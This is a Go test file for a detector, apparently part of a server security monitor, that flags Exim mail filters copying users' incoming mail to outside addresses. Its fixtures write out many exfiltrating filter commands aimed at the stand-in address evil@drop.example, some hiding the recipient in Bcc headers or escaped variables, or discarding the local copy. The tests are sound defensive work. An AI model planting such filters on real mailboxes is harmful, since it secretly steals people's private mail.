package checks

import (
	"errors"
	"fmt"
	"os"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

func TestEximMailRecipientBudget(t *testing.T) {
	for name, script := range map[string]string{
		"repeated file": `mail to "` + strings.Repeat("a@b,", 5000) + `c@d" expand file $home/` + strings.Repeat("d/", 1800) + "file",
		"large list":    `mail to "` + strings.Repeat("a@b,", 50000) + `c@d" return message`,
	} {
		if rules, err := parseEximFilter(script); !errors.Is(err, errAccountFileTooLarge) || len(rules) != 0 {
			t.Errorf("%s returned %d rules, %v, want the size limit", name, len(rules), err)
		}
	}
}

// All recipients of one mail command have the same local delivery. Repeating
// the comparison with every later rule can spend the budget midway through it.
func TestEximMailRecipientListKeepsOneDelivery(t *testing.T) {
	const n = 1100
	var script strings.Builder
	script.WriteString(`if first_delivery then mail to "`)
	for i := range n {
		fmt.Fprintf(&script, "user%d@example.org,", i)
	}
	script.WriteString(`" return message endif `)
	script.WriteString(strings.Repeat("if personal then finish endif ", n))
	got := scoreMailCommand(t, script.String(), nil)
	if len(got) != n {
		t.Fatalf("got %d recipients, want %d", len(got), n)
	}
	for _, f := range got {
		if !f.retainsLocalCopy || f.partialCopy {
			t.Fatalf("expected the normal delivery for %s", f.dest)
		}
	}
}

// A long condition still describes just one branch, however many separate
// mail commands the branch holds.
func TestEximMailScoresBranchOnce(t *testing.T) {
	const commands, terms = 128, 1024
	var body strings.Builder
	for i := range commands {
		fmt.Fprintf(&body, "mail to user%d@example.org return message ", i)
	}
	measure := func(n int) float64 {
		var script strings.Builder
		script.WriteString("if first_delivery ")
		for i := range n {
			fmt.Fprintf(&script, "and $h_subject: contains word%d ", i)
		}
		script.WriteString("then " + body.String() + "endif")
		rules := mustParseEximFilter(t, script.String())
		mb := filterMailbox{localPart: "bob", domain: "example.com"}
		return testing.AllocsPerRun(1, func() {
			got := scoreFilterRules(rules, mb, nil, nil)
			if len(got) != commands || !got[commands-1].retainsLocalCopy {
				t.Fatalf("want %d deliveries with a local copy, got %d", commands, len(got))
			}
		})
	}
	if extra := measure(terms) - measure(1); extra > terms {
		t.Errorf("scoring one condition with %d terms used %.0f extra allocations", terms, extra)
	}
}

func TestEximMailRejectsUnverifiedMessageText(t *testing.T) {
	withMockOS(t, &mockOS{readFile: func(string) ([]byte, error) {
		return []byte("$message_body"), errFileChanged
	}})
	mb := filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}
	rules := mustParseEximFilter(t, "mail to team@example.org expand file $home/reply")
	dropHarmlessMessageFiles(rules, mb)
	got := scoreFilterRules(rules, mb, nil, nil)
	if len(got) != 1 || got[0].kind != "pipe" || got[0].dest != "$home/reply" {
		t.Fatalf("got %+v, want only the unchecked message file", got)
	}
}

func scoreMailCommand(t *testing.T, script string, files map[string]string) []filterFinding {
	t.Helper()
	withMockOS(t, &mockOS{readFile: func(name string) ([]byte, error) {
		if text, ok := files[name]; ok {
			return []byte(text), nil
		}
		return nil, os.ErrNotExist
	}})
	mb := filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}
	rules := mustParseEximFilter(t, script)
	dropHarmlessMessageFiles(rules, mb)
	return scoreFilterRules(rules, mb, map[string]bool{"example.com": true}, nil)
}

// Exim sends a new message for "mail" and "vacation". It can hold the whole mail
// it answers, and the normal delivery goes on.
func TestEximMailCommandThatSendsTheMailOutIsAForward(t *testing.T) {
	const evil = "evil@drop.example"
	for name, tc := range map[string]struct {
		script string
		files  map[string]string
	}{
		"return message": {`mail to evil@drop.example return message`, nil},
		"body":           {`mail to evil@drop.example text "$message_body"`, nil},
		"cut body":       {`mail to evil@drop.example text "${substr{0}{400}{$message_body}}"`, nil},
		"escaped name":   {`mail to evil@drop.example text "\x24{message_body}"`, nil},
		"headers":        {`mail to evil@drop.example subject x text "$message_headers"`, nil},
		"cc":             {`mail cc evil@drop.example return message`, nil},
		"bcc of a reply": {`mail to $reply_address bcc evil@drop.example text "$message_body"`, nil},
		"in a list":      {`mail to "sam@example.com, evil@drop.example" return message`, nil},
		"after a hash":   {`mail to "#x, evil@drop.example" return message`, nil},
		"after a word":   {`mail to ":fail:, evil@drop.example" return message`, nil},
		"extra header":   {`mail to $reply_address extra_headers "X-A: 1\nBcc:\n evil@drop.example" return message`, nil},
		"last value":     {`mail to sam@example.com to evil@drop.example return message`, nil},
		"matched body":   {`if $message_body matches "(.*)" then mail to evil@drop.example text "$1" endif`, nil},
		"vacation":       {`vacation to evil@drop.example text "$message_body"`, nil},
		"message file":   {`mail to evil@drop.example expand file $home/m`, map[string]string{"/home/u/m": "Hi\n$message_body\n"}},
		"usual file":     {`vacation to evil@drop.example`, map[string]string{"/home/u/.vacation.msg": "$message_body"}},
	} {
		t.Run(name, func(t *testing.T) {
			got := scoreMailCommand(t, tc.script, tc.files)
			if len(got) != 1 || got[0].check != "email_filter_exfil" || got[0].dest != evil || !got[0].retainsLocalCopy {
				t.Fatalf("findings = %+v, want one copy to %s", got, evil)
			}
		})
	}

	for name, script := range map[string]string{
		"unknown address": `mail to "$h_x-to:" return message`,
		"computed header": `mail to $reply_address extra_headers "${if eq{a}{a}{Bcc: evil@drop.example}}" return message`,
	} {
		got := scoreMailCommand(t, script, nil)
		if len(got) != 1 || got[0].check != "email_filter_exfil" || got[0].recipient != "" {
			t.Errorf("%s: findings = %+v, want one forward to an unknown address", name, got)
		}
	}
}

func TestEximMailCommandThatForwardsNothingIsQuiet(t *testing.T) {
	for name, tc := range map[string]struct {
		script string
		files  map[string]string
	}{
		"local delivery":    {`mail to sam@example.com return message`, nil},
		"own address":       {`mail to "$local_part@$domain" text "$message_body"`, nil},
		"reply":             {`mail to $reply_address subject "Re: $h_subject:" text "You wrote: $message_body" return message`, nil},
		"reply to author":   {`mail to "${address:$h_from:}" return message`, nil},
		"default recipient": {`mail text "Got it" return message`, nil},
		"plain header":      {`mail to $reply_address extra_headers "Reply-To: x@drop.example\nX-Loop: 1" return message`, nil},
		"notice":            {`mail to pager@drop.example subject "New mail" text "Look at the mailbox"`, nil},
		"size":              {`mail to pager@drop.example text "$message_body_size bytes"`, nil},
		"other match":       {`if $h_subject: matches "(x)" then mail to pager@drop.example text "$1" endif`, nil},
		"plain file":        {`mail to pager@drop.example expand file $home/m`, map[string]string{"/home/u/m": "New mail"}},
		"literal file":      {`mail to pager@drop.example file $home/m`, map[string]string{"/home/u/m": "$message_body"}},
		"replaced value":    {`mail to evil@drop.example to sam@example.com return message`, nil},
	} {
		t.Run(name, func(t *testing.T) {
			if got := scoreMailCommand(t, tc.script, tc.files); len(got) != 0 {
				t.Fatalf("findings = %+v", got)
			}
		})
	}
}

// The forward is judged like "unseen deliver": for review while the mailbox
// keeps the mail, and Critical when the filter also discards it.
func TestEximMailCommandCopyDecidesSeverity(t *testing.T) {
	const send = "mail to evil@drop.example return message "
	for script, want := range map[string]string{
		send:                         copyKept,
		send + "save /dev/null":      copyLost,
		"save /dev/null " + send:     copyLost,
		send + `fail text "no user"`: copyLost,
	} {
		if got := judgedCopy(t, mustParseEximFilter(t, script), script); got != want {
			t.Errorf("%s: copy %s, want %s", script, got, want)
		}
	}
	if got := scoreMailCommand(t, send+"seen finish", nil); len(got) != 1 || got[0].severity != alert.Critical || got[0].retainsLocalCopy {
		t.Errorf("findings = %+v, want one forward without a copy", got)
	}
}
